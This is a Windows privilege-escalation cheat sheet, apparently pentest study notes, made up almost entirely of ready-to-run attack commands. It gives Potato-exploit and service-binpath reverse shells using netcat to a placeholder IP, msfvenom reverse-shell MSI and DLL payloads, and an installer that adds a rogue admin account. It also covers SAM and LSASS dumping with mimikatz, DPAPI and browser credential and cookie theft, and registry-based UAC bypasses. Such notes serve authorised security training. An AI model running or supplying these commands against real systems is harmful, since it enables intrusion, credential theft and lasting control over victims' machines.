Windows Privilege Escalation

### Quick Wins – Check These First

> [!EXAMPLE] Quick Wins
> ```powershell
> # Who am I and what privileges do I have?
> whoami
> whoami /all                # Full token info including privileges
> whoami /groups             # Group memberships
> whoami /priv               # Token privileges
> 
> # System information
> systeminfo
> systeminfo | findstr /i "OS Version"
> hostname
> net user                   # List users
> net localgroup administrators   # Members of local admin group
> 
> # Environment variables (credentials stored here sometimes)
> set
> Get-ChildItem Env:
> ```

### Token Privileges (High Value)

> [!EXAMPLE] Token Privileges
> ```powershell
> # SeImpersonatePrivilege → Potato attacks (JuicyPotato, PrintSpoofer, GodPotato)
> # SeAssignPrimaryTokenPrivilege → Same as above
> # SeBackupPrivilege → Read any file (SAM/SYSTEM dump)
> # SeRestorePrivilege → Write any file
> # SeDebugPrivilege → Debug/inject into processes (dump LSASS)
> # SeTakeOwnershipPrivilege → Take ownership of any object
> 
> # PrintSpoofer (Windows 10 / Server 2016/2019 with SeImpersonate)
> PrintSpoofer.exe -i -c cmd
> PrintSpoofer.exe -c "nc.exe <IP> 4444 -e cmd"
> 
> # GodPotato (more universal – works on Win Server 2012-2022)
> GodPotato.exe -cmd "cmd /c whoami"
> GodPotato.exe -cmd "nc.exe <IP> 4444 -e cmd.exe"
> 
> # JuicyPotato (older – Windows < Server 2019)
> JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c nc.exe <IP> 4444 -e cmd.exe" -t *
> ```

### Service Misconfigurations

> [!EXAMPLE] Service Misconfigurations
> ```powershell
> # Unquoted service paths (spaces in path without quotes = hijackable)
> wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows"
> sc qc <servicename>
> 
> # Writable service binary (replace binary with malicious one)
> icacls "C:\Program Files\<Service>\<service.exe>"
> # Look for (F) full control or (W) write for current user
> 
> # Writable service directory
> # If you can write to the directory, place a malicious binary with same name
> 
> # Weak service permissions (change service binary path)
> accesschk.exe -uwcqv "Authenticated Users" * /accepteula
> accesschk.exe -uwcqv "<username>" * /accepteula
> # If SERVICE_CHANGE_CONFIG → change binpath:
> sc config <service> binpath= "cmd.exe /c nc.exe <IP> 4444 -e cmd.exe"
> sc stop <service> && sc start <service>
> ```

### Registry & Stored Credentials

> [!EXAMPLE] Registry & Stored Credentials
> ```powershell
> # Search registry for passwords
> reg query HKLM /f password /t REG_SZ /s
> reg query HKCU /f password /t REG_SZ /s
> 
> # AutoLogon credentials (often plaintext!)
> reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
> 
> # VNC stored password
> reg query "HKCU\Software\ORL\WinVNC3\Password"
> reg query "HKCU\Software\TightVNC\Server"
> 
> # PuTTY stored sessions (may contain credentials)
> reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
> 
> # PowerShell history
> type C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
> Get-Content (Get-PSReadLineOption).HistorySavePath
> 
> # Search files for passwords
> findstr /sim /c: "password" *.txt *.ini *.config *.xml *.bat *.ps1
> dir /s *pass* *cred* *vnc* *.config 2>nul
> ```

### SAM/SYSTEM Hash Dump

> [!EXAMPLE] SAM/SYSTEM Hash Dump
> ```powershell
> # If you have admin/SYSTEM access – dump local hashes
> # Method 1: Volume Shadow Copy (bypasses file locks)
> vssadmin create shadow /for=C:
> copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\SAM
> copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\SYSTEM
> 
> # Method 2: reg save
> reg save HKLM\SAM C:\SAM
> reg save HKLM\SYSTEM C:\SYSTEM
> 
> # Crack offline with secretsdump (on attacker)
> secretsdump.py -sam SAM -system SYSTEM LOCAL
> 
> # Method 3: Mimikatz (requires SYSTEM or debug privilege)
> mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
> mimikatz.exe "token::elevate" "lsadump::sam" "exit"
> ```

### Scheduled Tasks

> [!EXAMPLE] Scheduled Tasks
> ```powershell
> # List all scheduled tasks
> schtasks /query /fo LIST /v
> Get-ScheduledTask | Where-Object {$_.Principal.UserId -ne "Users" -and $_.State -ne "Disabled"}
> 
> # Look for tasks running as SYSTEM with writable script/binary paths
> schtasks /query /fo LIST /v | findstr /i "task name\|run as user\|task to run"
> ```

### Automated Windows Enumeration

> [!EXAMPLE] Automated Windows Enumeration
> ```powershell
> # WinPEAS – most comprehensive (upload and run)
> .\winPEASx64.exe
> .\winPEASx64.exe quiet > winpeas_out.txt
> .\winPEASx64.exe systeminfo > winpeas_sysinfo.txt
> 
> # PrivescCheck PowerShell script (no binary needed)
> . .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report PrivescCheck_Report
> 
> # PowerUp (PowerSploit – older but reliable)
> . .\PowerUp.ps1; Invoke-AllChecks
> 
> # Seatbelt (offensive .NET situational awareness)
> .\Seatbelt.exe -group=all > seatbelt_out.txt
> .\Seatbelt.exe -group=user > seatbelt_user.txt    # User-focused checks only
> .\Seatbelt.exe CredEnum                           # Enumerate stored credentials
> ```

---

### AlwaysInstallElevated (MSI Privesc)

> [!EXAMPLE] AlwaysInstallElevated
> ```powershell
> # Check if both registry keys are set to 1 (both must be enabled)
> reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> # In PowerShell:
> Get-ItemProperty HKLM:\Software\Policies\Microsoft\Windows\Installer
> Get-ItemProperty HKCU:\Software\Policies\Microsoft\Windows\Installer
> 
> # If both = 1, generate malicious MSI payload
> msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f msi -o privesc.msi
> # OR add a local admin user:
> msfvenom -p windows/adduser USER=hacker PASS=Hacker123! -f msi -o adduser.msi
> 
> # Execute on target
> msiexec /quiet /qn /i C:\Temp\privesc.msi
> 
> # Metasploit check
> use exploit/windows/local/always_install_elevated
> ```

### DLL Hijacking

> [!EXAMPLE] DLL Hijacking
> ```powershell
> # Step 1: Find services/applications looking for missing DLLs
> # Use Process Monitor (Procmon) on a test machine with same config:
> # Filter: Result = NAME NOT FOUND, Path ends with .dll
> 
> # Step 2: Check DLL search order for a service
> # Windows DLL search order:
> # 1. KnownDLLs (registry)
> # 2. Application directory
> # 3. System directory (C:\Windows\System32)
> # 4. Windows directory (C:\Windows)
> # 5. Current directory
> # 6. PATH directories
> 
> # Step 3: Find writable directories in search path
> for %A in ("%path:";="%" "%") do ( icacls "%~A" 2>nul | findstr /i "(F) (M) (W) :WD" )
> 
> # Step 4: Generate malicious DLL
> msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f dll -o <missing_dll_name>.dll
> 
> # Step 5: Place DLL in writable directory and restart service
> sc stop <service> && sc start <service>
> 
> # PowerSploit Find-PathDLLHijack
> . .\PowerUp.ps1
> Find-PathDLLHijack
> Invoke-DllHijack -DllPath C:\Temp\wlbsctrl.dll
> ```

### DPAPI – Credential Extraction

> [!EXAMPLE] DPAPI
> ```powershell
> # DPAPI (Data Protection API) stores encrypted credentials
> # Accessible without admin if you have the user's password or are logged in as them
> 
> # Find DPAPI credential files
> dir C:\Users\<user>\AppData\Local\Microsoft\Credentials\ /a
> dir C:\Users\<user>\AppData\Roaming\Microsoft\Credentials\ /a
> 
> # Find DPAPI Master Keys
> dir C:\Users\<user>\AppData\Roaming\Microsoft\Protect\ /a /s
> 
> # Decrypt with mimikatz (if SYSTEM or user session)
> mimikatz# sekurlsa::dpapi
> mimikatz# dpapi::cred /in:C:\Users\<user>\AppData\Local\Microsoft\Credentials\<file>
> mimikatz# dpapi::masterkey /in:C:\Users\<user>\AppData\Roaming\Microsoft\Protect\<SID>\<file> /password:<pass>
> 
> # SharpDPAPI – .NET DPAPI extraction
> .\SharpDPAPI.exe credentials             # Extract all credentials
> .\SharpDPAPI.exe triage                  # Triage all DPAPI artifacts
> .\SharpDPAPI.exe machinemasterkeys       # Machine-level master keys (needs admin)
> 
> # Impacket DPAPI (from Linux with domain credentials)
> dpapi.py masterkey -file <masterkey_blob> -sid <SID> -password <user_password>
> dpapi.py credential -file <cred_blob> -key <masterkey>
> ```

### LAPS (Local Administrator Password Solution)

> [!EXAMPLE] LAPS
> ```powershell
> # LAPS stores randomised local admin passwords in AD (ms-Mcs-AdmPwd attribute)
> # Check if LAPS is installed on target
> dir "C:\Program Files\LAPS\CSE\"
> Get-Command Get-AdmPwdPassword -ErrorAction SilentlyContinue
> 
> # Read LAPS password (if you have permission)
> Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd | Select-Object Name,ms-Mcs-AdmPwd
> Get-ADComputer <computername> -Properties ms-Mcs-AdmPwd | Select ms-Mcs-AdmPwd
> 
> # From Linux (netexec)
> netexec ldap <DC-IP> -u <user> -p <pass> -M laps
> netexec smb <IP> -u <user> -p <pass> -M laps
> 
> # pyLAPS
> python3 pyLAPS.py --action get -d <domain> -u <user> -p <pass> --dc-ip <DC-IP>
> 
> # Check who can read LAPS passwords
> Find-AdmPwdExtendedRights -Identity <OU>    # PowerView
> ```

### UAC Bypass (Windows)

> [!EXAMPLE] UAC Bypass
> ```powershell
> # Check UAC level
> reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
> # 0 = No prompt (auto-elevate)
> # 2 = Prompt for credentials
> # 5 = Prompt for consent (default)
> 
> # Method 1: fodhelper.exe bypass (Windows 10 – no file needed)
> New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
> New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
> Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd /c start C:\Temp\shell.exe"
> Start-Process "C:\Windows\System32\fodhelper.exe"
> 
> # Method 2: eventvwr.exe bypass
> New-Item "HKCU:\Software\Classes\mscfile\shell\open\command" -Force
> Set-ItemProperty "HKCU:\Software\Classes\mscfile\shell\open\command" -Name "(default)" -Value "cmd.exe"
> Start-Process eventvwr.exe
> 
> # Method 3: Metasploit
> use exploit/windows/local/bypassuac_fodhelper
> use exploit/windows/local/bypassuac_eventvwr
> use post/multi/recon/local_exploit_suggester    # Find applicable local exploits
> 
> # UACME – comprehensive UAC bypass collection
> # https://github.com/hfiref0x/UACME
> .\Akagi64.exe 23    # Method 23 = fodhelper
> .\Akagi64.exe 41    # Method 41 = schtasks
> ```

### Credential Manager & Browser Credentials

> [!EXAMPLE] Credential Manager & Browser Credentials
> ```powershell
> # Windows Credential Manager
> cmdkey /list                         # List stored credentials
> vaultcmd /list                       # Vault info
> vaultcmd /listcreds:"Windows Credentials"
> 
> # Dump Credential Manager with mimikatz
> mimikatz# vault::cred
> mimikatz# vault::list
> 
> # LaZagne – comprehensive credential dumping (browsers, email, databases, etc.)
> .\LaZagne.exe all
> .\LaZagne.exe browsers
> .\LaZagne.exe windows
> .\LaZagne.exe sysadmin
> 
> # SharpChrome – extract Chrome credentials
> .\SharpChrome.exe logins          # Login credentials
> .\SharpChrome.exe cookies         # Browser cookies (session hijacking)
> 
> # From Linux (if you have access to user's profile)
> python3 pypykatz.py registry --sam SAM --system SYSTEM
> ```
